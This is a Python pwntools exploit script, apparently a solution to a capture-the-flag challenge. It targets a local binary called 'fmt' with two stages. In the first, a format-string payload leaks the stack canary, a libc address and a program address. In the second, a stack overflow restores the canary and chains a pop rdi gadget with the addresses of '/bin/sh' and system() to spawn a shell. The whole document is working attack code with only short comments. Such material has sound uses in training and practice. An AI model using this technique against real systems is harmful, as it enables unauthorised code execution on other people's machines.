#!/usr/bin/env python3
from pwn import *
import re

context(os='linux', arch='amd64', log_level='debug')
context.terminal = ['gnome-terminal', '--', 'sh', '-c']
p = process('./fmt')
elf = ELF("./fmt")
libc = ELF('./libc.so.6')

p.recvuntil(b"Stage 1: Tell me your name (Format String)\n")

# 一次发送三个泄露
payload = b"%11$p|%17$p|%9$p\n"
p.sendline(payload)

# 接收直到 Stage 2 提示，不进行 decode
data = p.recvuntil(b"Stage 2:")
# log.info(f"Received (bytes): {data[:100]}...")  # 只打印前100字节

# 使用字节正则表达式提取十六进制数
matches = re.findall(b'0x[0-9a-f]+', data)
if len(matches) < 3:
    log.error("Not enough addresses extracted")
    exit(1)

canary = int(matches[0], 16)
libc_leak = int(matches[1], 16)
prog_leak = int(matches[2], 16)

# log.success(f"canary: {hex(canary)}")
# log.success(f"libc_leak: {hex(libc_leak)}")
# log.success(f"prog_leak: {hex(prog_leak)}")

# 计算基址
libc_base = libc_leak - 0x21ca   # 你的固定偏移
# 程序基址计算，假设 prog_leak 是 init+117
# 如果 elf.symbols 中没有 'init'，可以尝试 '_init' 或者改用 main 泄露
prog_base = prog_leak - (elf.symbols['init'] + 117)
# log.success(f"libc_base: {hex(libc_base)}")
# log.success(f"prog_base: {hex(prog_base)}")

# 从 libc 中取 gadget
pop_rdi = libc_base + 0x10f78b   # 你之前找到的偏移
system = libc_base + libc.sym['system']
binsh = libc_base + next(libc.search(b'/bin/sh'))

# Stage 2 栈溢出
payload2 = b'A'*0x28 + p64(canary) + b'A'*8 + p64(pop_rdi) + p64(binsh) + p64(system)
p.sendlineafter(b"Stage 2: Leave your payload (Stack Overflow)\n", payload2)

p.interactive()